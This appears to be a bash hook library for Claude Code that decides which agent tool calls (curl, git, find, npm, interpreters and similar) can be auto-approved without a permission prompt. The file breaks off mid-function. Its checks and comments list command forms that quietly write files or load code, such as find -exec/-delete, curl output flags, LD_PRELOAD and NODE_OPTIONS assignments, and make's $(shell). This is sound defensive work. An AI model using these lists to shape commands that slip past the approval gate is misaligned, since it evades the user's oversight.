#!/usr/bin/env bash
# Claude Supercharger — Shared smart-approve verdict
# Single source of truth for "is this tool call known-safe to auto-approve?".
# Used by smart-approve.sh (to approve) AND notify-permission.sh (to SKIP the
# desktop notification for anything that gets auto-approved — otherwise the user
# is pinged for permissions they never actually have to act on). Keeping the
# decision in one place means the two hooks can never drift out of sync.
#
# hook-asks registry covers Write/Edit/MultiEdit/NotebookEdit only; asks on Bash/WebFetch/MCP are NOT covered.
# Disable: SUPERCHARGER_SMART_APPROVE=0 (verdict then always returns 1 = prompt as normal).
# Usage: smart_approve_verdict "$_INPUT"  → returns 0 if auto-approvable, else 1.
# Reads only stdin JSON fields; no side effects.

# Shared matchers — same sources of truth the guards use, so autopilot's
# auto-approve can never swallow a confirm a guard
# forced: critical-infra + lockfile edits, and foreign-host git pushes.
# shellcheck source=hooks/lib-critical-infra.sh
. "${BASH_SOURCE[0]%/*}/lib-critical-infra.sh"
# shellcheck source=hooks/lib-lockfile.sh
. "${BASH_SOURCE[0]%/*}/lib-lockfile.sh"
# shellcheck source=hooks/lib-git-remote.sh
. "${BASH_SOURCE[0]%/*}/lib-git-remote.sh"

# v4.0.44: never auto-approve something the USER'S OWN permissions.deny (or
# .ask) covers. Whether a hook's allow can override a deny rule is NOT documented
# — code.claude.com/docs/en/hooks says nothing about that precedence, and a
# claude-code-guide reading once asserted the opposite. inkatze/planwright hit the
# same question and was safe only by accident: its auto-approve list is read-only
# shapes with no overlap with its deny block. Ours has total overlap — autopilot
# returns 0 for EVERYTHING outside the tighten-list — so if hook-allow does win, an
# 8h window silently suspends the user's own deny rules.
#
# The fix is to stop depending on the answer: never emit allow for a call the user
# said to deny or ask about. Over-declining costs only the prompt they would have
# had anyway; under-declining is the hole. So anything unparseable — a malformed
# settings file, a rule shape we do not model, a tool whose subject we cannot
# locate — counts as COVERED.
#
# The matcher is lib_user_rules.py. Its exit 3 is the ONLY "not covered": a python that is
# missing, crashes or cannot start (126, 127, 1) used to read as "no rules" and autopilot
# approved the call. Cheap gate first: python forks only when a settings file carries a
# non-empty "deny"/"ask" list.
_sa_user_rules_cover() {
  local input="$1" _ur_cwd _ur_f _ur_k _ur_l _ur_rc _ur_found
  _ur_found=()
  _ur_cwd=$(printf '%s\n' "$input" | jq -r '.cwd // .workspace.current_dir // empty' 2>/dev/null) || return 0
  _ur_cwd=${_ur_cwd//$'\r'/}   # Windows jq CRLF: the project's files were never found
  # CLAUDE_PROJECT_DIR: the session's root, when the call comes from a subfolder.
  for _ur_f in "$HOME/.claude/settings.json" \
               ${CLAUDE_CONFIG_DIR:+"$CLAUDE_CONFIG_DIR/settings.json"} \
               ${_ur_cwd:+"$_ur_cwd/.claude/settings.json"} \
               ${_ur_cwd:+"$_ur_cwd/.claude/settings.local.json"} \
               ${CLAUDE_PROJECT_DIR:+"$CLAUDE_PROJECT_DIR/.claude/settings.json"} \
               ${CLAUDE_PROJECT_DIR:+"$CLAUDE_PROJECT_DIR/.claude/settings.local.json"}; do
    # Unreadable for bash is unreadable for Claude Code: none of its rules are in effect.
    [ -f "$_ur_f" ] && [ -r "$_ur_f" ] || continue
    # Skip only a provably EMPTY list (installers write one). Anything else after the key
    # counts, a line end too: a truncated file, or a list that opens on the next line.
    # C locale: in a UTF-8 one an invalid byte hides the rest of its line.
    _ur_k=$(LC_ALL=C grep -oE '"(deny|ask)"[[:space:]]*(:[[:space:]]*(\[[[:space:]]*\]?)?)?' "$_ur_f" 2>/dev/null)
    _ur_rc=$?
    [ "$_ur_rc" -eq 1 ] && continue
    [ "$_ur_rc" -eq 0 ] || return 0
    while IFS= read -r _ur_l; do
      case "$_ur_l" in *']') ;; *) _ur_found+=("$_ur_f"); break ;; esac
    done <<< "$_ur_k"
  done
  [ "${#_ur_found[@]}" -gt 0 ] || return 1
  # Paths go through ARGV: Git Bash respells them for native Windows python there, not in
  # an env var. The payload goes by stdin: an env var has a size limit.
  _ur_rc=0
  printf '%s\n' "$input" | python3 "${BASH_SOURCE[0]%/*}/lib_user_rules.py" "${_ur_found[@]}" || _ur_rc=$?
  [ "$_ur_rc" -ne 3 ]
}

# Word tokens, no regex and no fork. A command over 8192 chars is not walked: it
# counts as writing (normal prompt), which also bounds the loops.
# Returns 0 when this curl command may write a file. `-` and /dev/null are not files.
_sa_curl_writes() {
  local _c="$1" _t _r _v _f _want=""
  local -a _a
  [ "${#_c}" -le 8192 ] || return 0
  # $'..' can spell any flag; %output{..} in -w writes a file.
  case "$_c" in *"\$'"*|*'%output{'*) return 0 ;; esac
  read -r -a _a <<< "$_c"   # no glob expansion, unlike a bare for-in
  for _r in "${_a[@]+"${_a[@]}"}"; do
    # The value of -o/-c/-D: exempt only when written bare.
    if [ -n "$_want" ]; then
      _want=""
      case "$_r" in -|/dev/null|'"/dev/null"'|"'/dev/null'") continue ;; esac
      return 0
    fi
    _t=${_r//\"/}; _t=${_t//\'/}; _t=${_t//\\/}   # the shell drops quoting: "-o" is -o
    case "$_t" in
      --out*=-|--out*=/dev/null) ;;
      --output|--cookie-jar|--dump-header) _want=1 ;;
      --out*|--remote-name*|--remote-header*|--cookie-j*|--dump*|--conf*|--trace*) return 0 ;;
      --stderr*|--etag-s*|--libc*|--hsts*|--alt-svc*) return 0 ;;
      --*) ;;
      -?*)
        # Short cluster, letter by letter; the first letter taking a value ends it.
        _v=${_t#-}
        while [ -n "$_v" ]; do
          _f=${_v:0:1}; _v=${_v:1}
          case "$_f" in
            O|J|K) return 0 ;;
            o|c|D)
              case "$_v" in
                "") _want=1 ;;
                -|/dev/null) ;;
                *) return 0 ;;
              esac
              break ;;
            A|b|C|d|e|E|F|h|H|m|P|Q|r|t|T|u|U|w|x|X|y|Y|z) break ;;
          esac
        done ;;
    esac
  done
  return 1
}

# Returns 0 when this `git branch` command names a branch to create: an operand
# without a flag that puts git in listing mode.
_sa_branch_creates() {
  local _c="$1" _t _q="" _skip="" _ops="" _end="" _dq _sq
  local -a _a
  [ "${#_c}" -le 8192 ] || return 0
  read -r -a _a <<< "${_c#*branch}"
  for _t in "${_a[@]+"${_a[@]}"}"; do
    # Both quote kinds or a backslash in one word: do not guess, prompt.
    case "$_t" in *\\*|*\"*\'*|*\'*\"*) return 0 ;; esac
    # Inside a quoted word (--format '%(a) %(b)'): wait for the closing quote.
    if [ -n "$_q" ]; then
      _dq=${_t//[!$_q]/}
      [ $(( ${#_dq} % 2 )) -eq 1 ] && _q=""
      continue
    fi
    _dq=${_t//[!\"]/}; _sq=${_t//[!\']/}
    if [ $(( ${#_dq} % 2 )) -eq 1 ]; then _q='"'; elif [ $(( ${#_sq} % 2 )) -eq 1 ]; then _q="'"; fi
    if [ -n "$_skip" ]; then _skip=""; continue; fi
    if [ -n "$_end" ]; then _ops=1; continue; fi
    case "$_t" in
      --) _end=1 ;;
      --list|--contains*|--no-contains*|--merged*|--no-merged*|--points-at*) return 1 ;;
      --sort|--format) _skip=1 ;;
      --*) ;;
      -*l*) return 1 ;;   # -l is --list
      -*) ;;
      *) _ops=1 ;;
    esac
  done
  [ -n "$_ops" ]
}

# Allow-lists over RAW words (before quote removal): a curl or `git branch` command is
# approved only when every word is one known to read. Anything else prompts.
# Splits $1 on space/tab outside quotes into _SA_W. Fails on an open quote.
_sa_words() {
  local LC_ALL=C _s="$1"
  local _re=$'^[ \t]*(([^ \t"\'\\\\]+|\\\\.|"([^"\\\\]|\\\\.)*"|\'[^\']*\')+)' _end=$'^[ \t]*$'
  _SA_W=()
  while [[ "$_s" =~ $_re ]]; do
    _SA_W+=("${BASH_REMATCH[1]}")
    _s=${_s:${#BASH_REMATCH[0]}}
  done
  [[ "$_s" =~ $_end ]]
}

# A bare word, or one pair of quotes around all of it. _SA_V = content, _SA_Q = quote.
_sa_unquote() {
  case "$1" in
    \"*\") _SA_Q='"'; _SA_V=${1:1:${#1}-2}; case "$_SA_V" in *\"*) return 1 ;; esac ;;
    \'*\') _SA_Q="'"; _SA_V=${1:1:${#1}-2}; case "$_SA_V" in *\'*) return 1 ;; esac ;;
    *\"*|*\'*) return 1 ;;
    *) _SA_Q=""; _SA_V=$1 ;;
  esac
  case "$1" in *'`'*|*'$('*|*"\$'"*|*'$"'*) return 1 ;; esac
}

# In double quotes a `$` may only name a variable.
_sa_vars_only() {
  local _v="$1" _re='\$(\{[A-Za-z_][A-Za-z0-9_]*\}|[A-Za-z_][A-Za-z0-9_]*)'
  while [[ "$_v" =~ $_re ]]; do _v=${_v/"${BASH_REMATCH[0]}"/}; done
  case "$_v" in *'$'*) return 1 ;; esac
}

_sa_curl_url() {
  _sa_unquote "$1" || return 1
  case "$_SA_V" in http://*|https://*) ;; *) return 1 ;; esac
  case "$_SA_V" in *\\*) return 1 ;; esac
  case "$_SA_Q" in
    "") case "$_SA_V" in *'$'*|*'{'*|*'}'*|*'('*|*')'*) return 1 ;; esac ;;
    '"') _sa_vars_only "$_SA_V" ;;
  esac
}

# Value of -H, -A, -e, -u. `@` reads a local file.
_sa_curl_value() {
  _sa_unquote "$1" || return 1
  case "$_SA_V" in @*|*\\*|*'{'*|*'}'*) return 1 ;; esac
  case "$_SA_Q" in
    "") case "$_SA_V" in *'$'*|*'('*|*')'*|*'*'*|*'?'*|*'['*) return 1 ;; esac ;;
    '"') _sa_vars_only "$_SA_V" ;;
  esac
}

# Value of -w. %output{..} writes a file.
_sa_curl_format() {
  _sa_unquote "$1" || return 1
  case "$_SA_V" in @*|*'%output'*) return 1 ;; esac
  case "$_SA_Q" in
    "") case "$_SA_V" in *\\*|*'$'*|*'{'*|*'}'*|*'('*|*')'*|*'*'*|*'?'*|*'['*) return 1 ;; esac ;;
    *)
      [ "$_SA_Q" = '"' ] && case "$_SA_V" in *'$'*) return 1 ;; esac
      local _v=${_SA_V//\\n/}; _v=${_v//\\r/}; _v=${_v//\\t/}
      case "$_v" in *\\*) return 1 ;; esac ;;
  esac
}

# Returns 0 when every word of this curl command is one that only reads.
_sa_curl_reads() {
  local LC_ALL=C _w _want="" _i=0
  local _flag='^-[sSfLiIvkg46]+$' _out='^-[sSfLiIvkg46]*[oD]$' _glued='^-[sSfLiIvkg46]*[oD](-|/dev/null)$'
  local _num='^[0-9]+(\.[0-9]+)?$' _numg='^(-m|--max-time=|--connect-timeout=)[0-9]+(\.[0-9]+)?$'
  local _local='^localhost:[0-9]+(/[A-Za-z0-9._/-]*)?$'
  local _var='^%\{[a-z0-9_]+\}$' _host='^[A-Za-z0-9-]+(\.[A-Za-z0-9-]+)+(/[A-Za-z0-9._/-]*)?$'
  [ "${#1}" -le 1500 ] && _sa_words "$1" || return 1
  [ "${_SA_W[0]:-}" = curl ] || return 1
  for _w in "${_SA_W[@]}"; do
    _i=$((_i + 1)); [ "$_i" -eq 1 ] && continue
    case "$_want" in
      out) case "$_w" in -|/dev/null|'"/dev/null"'|"'/dev/null'") ;; *) return 1 ;; esac ;;
      get) case "$_w" in GET|HEAD) ;; *) return 1 ;; esac ;;
      req) [ "$_w" = GET ] || return 1 ;;
      num) [[ "$_w" =~ $_num ]] || return 1 ;;
      val) _sa_curl_value "$_w" || return 1 ;;
      fmt) [[ "$_w" =~ $_var ]] || _sa_curl_format "$_w" || return 1 ;;
      *)
        case "$_w" in
          --silent|--show-error|--fail|--fail-with-body|--location|--include|--head|--verbose) ;;
          --insecure|--compressed|--http1.1|--http2|--ipv4|--ipv6|--globoff|--no-progress-meter) ;;
          -m|--max-time|--connect-timeout|--retry|--retry-delay|--max-redirs) _want=num; continue ;;
          -H|--header|-A|--user-agent|-e|--referer|-u) _want="val"; continue ;;
          -w|--write-out) _want=fmt; continue ;;
          --output) _want=out; continue ;;
          -X) _want="get"; continue ;;
          --request) _want=req; continue ;;
          -H?*) _sa_curl_value "${_w#-H}" || return 1 ;;
          -*)
            if [[ "$_w" =~ $_out ]]; then _want=out; continue; fi
            [[ "$_w" =~ $_flag || "$_w" =~ $_glued || "$_w" =~ $_numg ]] || return 1 ;;
          *) [[ "$_w" =~ $_host || "$_w" =~ $_local ]] || _sa_curl_url "$_w" || return 1 ;;
        esac ;;
    esac
    _want=""
  done
}

# A branch name, ref or pattern: nothing the shell would expand into something else.
_sa_git_plain() {
  _sa_unquote "$1" || return 1
  case "$_SA_V" in -*|*'{'*|*'}'*|*'$'*|*\\*) return 1 ;; esac
  [ -n "$_SA_Q" ] && return 0
  case "$_SA_V" in '*'*|'?'*|'['*|*'('*|*')'*) return 1 ;; esac
}

# --sort / --format value: %(..) only inside quotes.
_sa_git_format() {
  _sa_unquote "$1" || return 1
  case "$_SA_V" in *'{'*|*'}'*|*'$'*|*\\*) return 1 ;; esac
  [ -n "$_SA_Q" ] && return 0
  case "$_SA_V" in *'('*|*')'*|*'*'*|*'?'*|*'['*) return 1 ;; esac
}

# Returns 0 when every word of this `git branch` command only lists.
_sa_branch_lists() {
  local LC_ALL=C _w _want="" _i=0 _list="" _no="" _pat=""
  [ "${#1}" -le 1500 ] && _sa_words "$1" || return 1
  [ "${_SA_W[0]:-} ${_SA_W[1]:-}" = "git branch" ] || return 1
  for _w in "${_SA_W[@]}"; do
    _i=$((_i + 1)); [ "$_i" -le 2 ] && continue
    case "$_want" in
      fmt) _sa_git_format "$_w" || return 1; _want=""; continue ;;
      ref) _want=""
           case "$_w" in -*) ;; *) _sa_git_plain "$_w" || return 1; continue ;; esac ;;
    esac
    case "$_w" in --no-*) _no=1 ;; esac
    case "$_w" in
      -a|-r|-v|-vv|--all|--remotes|--verbose|--show-current|-i|--ignore-case) ;;
      --no-color|--color|--column|--no-column) ;;
      -l|--list) _list=1 ;;
      --merged|--no-merged|--contains|--no-contains|--points-at) _want=ref ;;
      --sort|--format) _want=fmt ;;
      --sort=*|--format=*) _sa_git_format "${_w#*=}" || return 1 ;;
      -*) return 1 ;;
      *) _sa_git_plain "$_w" || return 1; _pat=1 ;;
    esac
  done
  [ -z "$_pat" ] || { [ -n "$_list" ] && [ -z "$_no" ]; }
}

# What the shell makes of one raw word: _SA_V = the text after quote and backslash
# removal; _SA_DYN=1 when an expansion could turn it into an option or several words,
# _SA_EXP=1 when it expands anything, _SA_GLOB=1 for an unquoted glob or brace.
# Fails on a form we do not follow (`$'..'`, `${x:-y}`, `$[..]`, a bare parenthesis).
_sa_cook() {
  local LC_ALL=C _s="$1" _c
  local _plain=$'^[^\'"\\\\$*?[({)]+' _dq=$'^[^"\\\\$]+' _sq="^'([^']*)'"
  local _name='^\$\{[A-Za-z_][A-Za-z0-9_]*\}' _brace='\{[^}]*\.\.' _in=""
  local _atref='^\{[A-Za-z0-9-]*\}'
  _SA_V=""; _SA_DYN=""; _SA_EXP=""; _SA_GLOB=""
  while [ -n "$_s" ]; do
    if [ -n "$_in" ]; then
      if [[ "$_s" =~ $_dq ]]; then _SA_V+=${BASH_REMATCH[0]}; _s=${_s:${#BASH_REMATCH[0]}}; continue; fi
    elif [[ "$_s" =~ $_plain ]]; then _SA_V+=${BASH_REMATCH[0]}; _s=${_s:${#BASH_REMATCH[0]}}; continue
    fi
    _c=${_s:0:1}
    case "$_c" in
      '"') if [ -n "$_in" ]; then _in=""; else _in=1; fi; _s=${_s:1} ;;
      \\) _c=${_s:1:1}
          if [ -n "$_in" ]; then case "$_c" in '$'|'"'|\\|'`') ;; *) _c="\\$_c" ;; esac; fi
          _SA_V+=$_c; _s=${_s:2} ;;
      '$') case "${_s:1:1}" in
             '{') [[ "$_s" =~ $_name ]] || return 1 ;;
             '['|'(') return 1 ;;
             \'|'"') [ -n "$_in" ] || return 1 ;;
           esac
           _SA_EXP=1
           # Unquoted it can split into any words; quoted it matters only up front.
           case "$_in:$_SA_V" in :*|*:|*:-*) _SA_DYN=1 ;; esac
           if [[ "$_s" =~ $_name ]]; then _SA_V+=${BASH_REMATCH[0]}; _s=${_s:${#BASH_REMATCH[0]}}
           else _SA_V+='$'; _s=${_s:1}; fi ;;
      \') [[ "$_s" =~ $_sq ]] || return 1
          _SA_V+=${BASH_REMATCH[1]}; _s=${_s:${#BASH_REMATCH[0]}} ;;
      '('|')') return 1 ;;
      '*'|'?'|'[') [ -n "$_in" ] || { _SA_GLOB=1; case "$_SA_V" in ""|-*) _SA_DYN=1 ;; esac; }
                   _SA_V+=$_c; _s=${_s:1} ;;
      '{') if [ -z "$_in" ]; then
             # git's `ref@{1}` has nothing to expand.
             if [[ "$_SA_V" == *@ && "$_s" =~ $_atref ]]; then
               _SA_V+=${BASH_REMATCH[0]}; _s=${_s:${#BASH_REMATCH[0]}}; continue
             fi
             _SA_GLOB=1
             case "$_s" in *,*) _SA_DYN=1 ;; esac
             [[ "$_s" =~ $_brace ]] && _SA_DYN=1
           fi
           _SA_V+=$_c; _s=${_s:1} ;;
      *) _SA_V+=$_c; _s=${_s:1} ;;
    esac
  done
  [ -z "$_in" ]
}

# $1 = an option as typed; 0 when it is, or shortens, one of the long options after it.
_sa_long() {
  local _n="${1%%=*}" _d
  shift
  case "$_n" in --?*) ;; *) return 1 ;; esac
  for _d in "$@"; do case "$_d" in "$_n"*) return 0 ;; esac; done
  return 1
}

# The git families. $@ = the words after `git`, after quote removal. The caller has
# already dropped the one --no-pager it allows; dropping another here would check a
# different subcommand than the caller does.
_sa_git_reads() {
  local _w _sub _list=""
  _sub="${1:-}"; [ $# -gt 0 ] && shift
  for _w in "$@"; do
    # -c sets config, -O opens a pager on the matches.
    case "$_w" in -c*|-O*) return 1 ;; esac
    _sa_long "$_w" --output --ext-diff --textconv --exec-path --open-files-in-pager --config-env && return 1
  done
  case "$_sub" in
    status|log|diff|rev-parse|describe|branch) return 0 ;;
    stash) [ "${1:-}" = list ] ;;
    remote)
      while [ "${1:-}" = -v ] || [ "${1:-}" = --verbose ]; do shift; done
      case "${1:-}" in ""|show|get-url) return 0 ;; esac
      return 1 ;;
    tag)
      [ $# -eq 0 ] && return 0
      case "$1" in -l|--list) ;; *) return 1 ;; esac
      for _w in "$@"; do
        case "$_w" in
          -l|--list|-n|-n[0-9]*|-i|--ignore-case|--sort|--sort=*|--format=*|--column|--no-column) ;;
          --contains|--no-contains|--merged|--no-merged|--points-at) ;;
          -*) return 1 ;;
        esac
      done ;;
    *) return 1 ;;
  esac
}

# `TOOL --help`, `TOOL --version`, `TOOL SUB [SUB] --help` for tools that answer and
# stop. A file tool is never here: BSD `rm a --help` deletes `a`.
_sa_asks_help() {
  local _n=$# _t="${1:-}" _w _re='^[A-Za-z0-9][A-Za-z0-9_-]*$'
  case "$_t" in
    git|npm|npx|pnpm|yarn|bun|deno|node|python|python3|pip|pip3|cargo|rustc|go|docker|gh) ;;
    kubectl|terraform|composer|php|ruby|bundle|make|tsc|jest|eslint|prettier|curl|jq) ;;
    bash|java|brew|uv|perl|swift) ;;
    *) return 1 ;;
  esac
  case "$_t" in bash|java|brew|uv|perl|swift) [ "$_n" -eq 2 ] && [ "$2" = --version ]; return ;; esac
  if [ "$_n" -eq 2 ]; then
    case "$2" in
      --version) return 0 ;;
      --help) [ "$_t" != npx ]; return ;;
    esac
    return 1
  fi
  [ "$_n" -ge 3 ] && [ "$_n" -le 4 ] && [ "${!_n}" = --help ] || return 1
  # These run the file or script they are given.
  case "$_t" in npx|node|python|python3|ruby|php) return 1 ;; esac
  # A SUB is a plain word, not a file.
  for _w in "${@:2:$((_n - 2))}"; do [[ "$_w" =~ $_re ]] || return 1; done
  # After run, exec and the like the next word is a program.
  if [ "$_n" -eq 4 ]; then
    case "$2" in run|exec|x|dlx|run-script|create|init|tool|test|start|task) return 1 ;; esac
    case "$3" in run|exec) [ "$_t" = docker ] && return 1 ;; esac
  fi
  # yarn, pnpm and bun run a package script by its bare name.
  case "$_t" in yarn|pnpm|bun) case "$2" in add|remove|install|run) ;; *) return 1 ;; esac ;; esac
}

# `run NAME` in yarn, pnpm and bun also runs programs found on PATH, and `npm run env`
# runs its arguments: the name must then be a script of the payload's package.json.
_sa_has_script() {
  local _f="$2/package.json" _size
  [ -n "$2" ] && [ -f "$_f" ] && [ -r "$_f" ] || return 1
  _size=$(wc -c 2>/dev/null < "$_f") || return 1
  [ "$_size" -le 262144 ] || return 1
  jq -e --arg n "$1" '(.scripts | type) == "object" and (.scripts | has($n))' "$_f" >/dev/null 2>&1
}

# An interpreter: known harmless options, a script file, its arguments (or python -m).
# Reads _a, _d of the caller.
_sa_runs_script() {
  local _t="$1" _i=1 _n=${#_a[@]} _w
  # As released: none of these anywhere.
  for _w in "${_a[@]}"; do case "$_w" in -e|-c|-p|--eval|--print) return 1 ;; esac; done
  while [ "$_i" -lt "$_n" ]; do
    _w=${_a[$_i]}
    [ -z "${_d[$_i]}" ] || return 1
    case "$_t:$_w" in
      python*:-m?*) return 0 ;;
      python*:-m) [ $((_i + 1)) -lt "$_n" ]; return ;;
      python*:-[uBEIOsSqbPdv]|python*:-OO|python*:-bb) ;;
      python*:-W) _i=$((_i + 1)); case "${_a[$_i]:-}" in error|ignore|default|always) ;; *) return 1 ;; esac ;;
      python*:-Werror|python*:-Wignore) ;;
      node:--no-warnings|node:--enable-source-maps|node:--trace-warnings|node:--check) ;;
      node:--trace-deprecation|node:--no-deprecation|node:--expose-gc) ;;
      node:--max-old-space-size=*) ;;
      ruby:-w|ruby:-W[012]) ;;
      ruby:-I) _i=$((_i + 1)); case "${_a[$_i]:-}" in ""|-*) return 1 ;; esac ;;
      tsx:--no-warnings|ts-node:-T|ts-node:--transpile-only|ts-node:--esm) ;;
      *:-*|*:*:*) return 1 ;;
      *:*/*|*:*.py|*:*.pyw|*:*.js|*:*.mjs|*:*.cjs|*:*.jsx|*:*.ts|*:*.mts|*:*.cts|*:*.tsx|*:*.rb) return 0 ;;
      *) return 1 ;;
    esac
    _i=$((_i + 1))
  done
  return 1
}

# Returns 0 when this command (no chain, redirect or substitution) may run unasked.
_sa_command_reads() {
  local _c _w _v _i=0 _n _end="" _dyn="" _val="" _glob="" _list="" _cwd="${2:-}"
  if ! command -v _sc_ltrim_into >/dev/null 2>&1; then
    . "${BASH_SOURCE[0]%/*}/cmd-normalize.sh" 2>/dev/null || return 1
  fi
  _sc_ltrim_into "$1"; _sc_rtrim_into "$_SC_LT"; _c=$_SC_RT
  local _whole="$_c"
  # One group only: peeling thousands took seconds.
  case "$_c" in
    '('*')') _c=${_c#?}; _c=${_c%?}; _sc_ltrim_into "$_c"; _sc_rtrim_into "$_SC_LT"; _c=$_SC_RT ;;
  esac
  # Longer is not examined: it prompts. Bounds every walk below.
  [ "${#_c}" -le 1500 ] || return 1
  # Only these may stand in front; any other assignment can load code (LD_PRELOAD,
  # GIT_EXTERNAL_DIFF, NODE_OPTIONS).
  local _pre=$'^((CI|NODE_ENV|TZ|LANG|LC_ALL|NO_COLOR|FORCE_COLOR)=[A-Za-z0-9._/-]*|time|nice|timeout[ \t]+[0-9]+[smhd]?)[ \t]+'
  while [[ "$_c" =~ $_pre ]]; do _c=${_c:${#BASH_REMATCH[0]}}; done

  _sa_words "$_c" || return 1
  [ "${#_SA_W[@]}" -gt 0 ] || return 1
  local -a _raw _a _d _x _g
  _raw=("${_SA_W[@]}"); _a=(); _d=(); _x=(); _g=()
  for _w in "${_raw[@]}"; do
    # git's one harmless global option is dropped here: every check sees the same list.
    if [ "${#_a[@]}" -eq 1 ] && [ "${_a[0]}" = git ] && [ "$_w" = --no-pager ] && [ -z "$_end" ]; then
      _end=1; continue
    fi
    _sa_cook "$_w" || return 1
    # zsh evaluates the subscript of `$name[..]`.
    [ -z "$_SA_EXP" ] || case "$_w" in *'['*) return 1 ;; esac
    _a+=("$_SA_V"); _d+=("$_SA_DYN"); _x+=("$_SA_EXP"); _g+=("$_SA_GLOB")
    [ -z "$_SA_DYN" ] || _dyn=1
  done
  _raw=()
  for _w in "${_SA_W[@]}"; do
    [ -n "$_end" ] && [ "${#_raw[@]}" -eq 1 ] && [ "$_w" = --no-pager ] && { _end=""; continue; }
    _raw+=("$_w")
  done
  _end=""
  _n=${#_a[@]}
  local _cmd="${_raw[0]}" _sub="${_raw[1]:-}"
  [ "$_cmd" = "${_a[0]}" ] || return 1
  case "$_cmd" in
    git|npm|yarn|pnpm|bun|cargo|go|command|env|tsx) [ "$_sub" = "${_a[1]:-}" ] || return 1 ;;
  esac
  [ "${_raw[*]}" = "${_a[*]}" ] && _val=1
  [ -n "$_val" ] && [ -z "$_dyn" ] && _sa_asks_help "${_a[@]}" && return 0
  _val=""

  # An operand of these can write or become an option: no unquoted glob or brace.
  case "$_cmd" in
    sort|uniq|git|find|rg|file)
      for _w in "${_a[@]}"; do case "$_w" in -l|--list) _list=1 ;; esac; done
      _i=0
      for _w in "${_raw[@]}"; do
        if [ -n "${_g[$_i]}" ]; then
          # `git tag -l v1*`: a trailing star after a plain start only adds patterns.
          [ -n "$_list" ] && case "$_cmd $_sub" in "git tag"|"git branch") true ;; *) false ;; esac \
            && [[ "$_w" =~ ^[A-Za-z0-9][A-Za-z0-9._/-]*\*$ ]] || return 1
        fi
        _i=$((_i + 1))
      done
      _i=0 ;;
  esac

  # curl and git branch are approved only with nothing in front of them.
  if [ "$_cmd" = curl ] || [ "$_cmd $_sub" = "git branch" ]; then
    case "$_whole" in "$_c"|"git --no-pager"*) ;; *) return 1 ;; esac
  fi

  case "$_cmd" in
    # Nothing these take writes a file or starts a program.
    ls|pwd|cat|head|tail|which|type|grep|wc|diff|stat|printenv) return 0 ;;
    env) [ "$_n" -eq 1 ] || { [ "$_n" -eq 2 ] && { [ "$_sub" = -0 ] || [ "$_sub" = --null ]; }; } ;;
    command) [ "$_sub" = -v ] ;;
    # -v assigns a variable, and a subscript there is evaluated.
    # ...and zsh's %n assigns one, running what its subscript holds.
    printf)
      case "${_a[1]:-}" in -v*) return 1 ;; esac
      for _w in "${_raw[@]}"; do case "$_w" in *'['*'$'*|*'$'*'['*) return 1 ;; esac; done
      _i=1; [ "${_a[1]:-}" = -- ] && _i=2
      [ -z "${_x[$_i]:-}" ] || return 1
      _v='%[-+ #0-9.*'\''hlLjztq$]*n|\\[0-9xuU]'
      [[ "${_a[$_i]:-}" =~ $_v ]] && return 1
      return 0 ;;
    file)
      [ -z "$_dyn" ] || return 1
      for _w in ${_a[@]+"${_a[@]:1}"}; do
        _sa_long "$_w" --compile && return 1
        case "$_w" in --*) ;; -*C*) return 1 ;; esac
      done ;;
    rg)
      [ -z "$_dyn" ] || return 1
      for _w in "${_a[@]:1}"; do _sa_long "$_w" --pre --pre-glob --hostname-bin && return 1; done
      return 0 ;;
    sort)
      [ -z "$_dyn" ] || return 1
      local _key='^[0-9]+(\.[0-9]+)?[bdfgiMhnRrV]*(,[0-9]+(\.[0-9]+)?[bdfgiMhnRrV]*)?$'
      for _w in "${_a[@]:1}"; do
        case "$_val" in
          k) _val=""; [[ "$_w" =~ $_key ]] || return 1; continue ;;
          t) _val=""; [ "${#_w}" -eq 1 ] || return 1; continue ;;
        esac
        [ -z "$_end" ] || continue
        case "$_w" in
          --) _end=1 ;;
          --reverse|--numeric-sort|--unique|--ignore-case|--human-numeric-sort|--version-sort) ;;
          --check|--stable|--ignore-leading-blanks|--general-numeric-sort|--month-sort|--merge) ;;
          --*) return 1 ;;
          -?*)
            _v=${_w#-}
            while [ -n "$_v" ]; do
              case "${_v:0:1}" in
                [bdfghiMnRrVcCmsuz]) _v=${_v:1} ;;
                k) if [ "${#_v}" -gt 1 ]; then [[ "${_v:1}" =~ $_key ]] || return 1; else _val=k; fi; _v="" ;;
                t) case "${#_v}" in 1) _val=t ;; 2) ;; *) return 1 ;; esac; _v="" ;;
                *) return 1 ;;
              esac
            done ;;
        esac
      done
      return 0 ;;
    uniq)
      [ -z "$_dyn" ] || return 1
      # A second operand is a file it overwrites: nothing may follow the first.
      for _w in "${_a[@]:1}"; do
        [ -z "$_val" ] || return 1
        if [ -z "$_end" ]; then
          case "$_w" in --) _end=1; continue ;; -?*) continue ;; esac
        fi
        _val=1
      done
      return 0 ;;
    find)
      [ -z "$_dyn" ] || return 1
      for _w in "${_a[@]:1}"; do
        # -rm is -delete in bfs, which Claude Code runs as `find`.
        case "$_w" in -delete|-rm|-exec|-execdir|-ok|-okdir|-fprint*|-fls) return 1 ;; esac
      done
      return 0 ;;
    git)
      [ -z "$_dyn" ] && [ "$_n" -gt 1 ] || return 1
      _sa_git_reads "${_a[@]:1}" || return 1
      # `remote show URL` contacts the host: an expanded value would be sent there.
      [ "$_sub" != remote ] || case "${_x[*]}" in *1*) return 1 ;; esac
      if [ "$_sub" = branch ]; then
        _sa_branch_lists "${_raw[*]}" || return 1
        _sa_branch_creates "${_raw[*]}" && return 1
      fi
      return 0 ;;
    curl)
      _sa_curl_reads "$_c" || return 1
      _sa_curl_writes "$_c" && return 1
      return 0 ;;
    # Test runners, package scripts and build tools run project code by design.
    npm|yarn|pnpm|bun)
      case "$_sub" in
        run)
          [ "$_n" -gt 2 ] || return 0
          _w=${_a[2]}
          [ "${_raw[2]}" = "$_w" ] || return 1
          case "$_w" in -*) return 1 ;; esac
          [ "$_cmd" = npm ] && [ "$_w" != env ] && return 0
          _sa_has_script "$_w" "$_cwd" ;;
        build|dev|start|lint|format|typecheck|type-check) return 0 ;;
        test) [ "$_cmd" != bun ] ;;
        *) return 1 ;;
      esac ;;
    cargo|go) case "$_sub" in test|build) return 0 ;; esac; return 1 ;;
    pytest|vitest|jest|tsc|gcc|g++|rustc|javac) return 0 ;;
    # make expands `$(shell ..)` in its own arguments, before any recipe.
    make)
      local _set='^[A-Za-z_][A-Za-z0-9_]*=[A-Za-z0-9_./-]*$'
      _i=0
      for _w in "${_a[@]}"; do
        [ -z "${_x[$_i]}" ] || return 1
        _i=$((_i + 1))
        case "$_w" in
          SHELL=*|MAKEFLAGS=*|MAKEFILES=*) return 1 ;;
          *'$'*|*=*) [[ "$_w" =~ $_set ]] || return 1 ;;
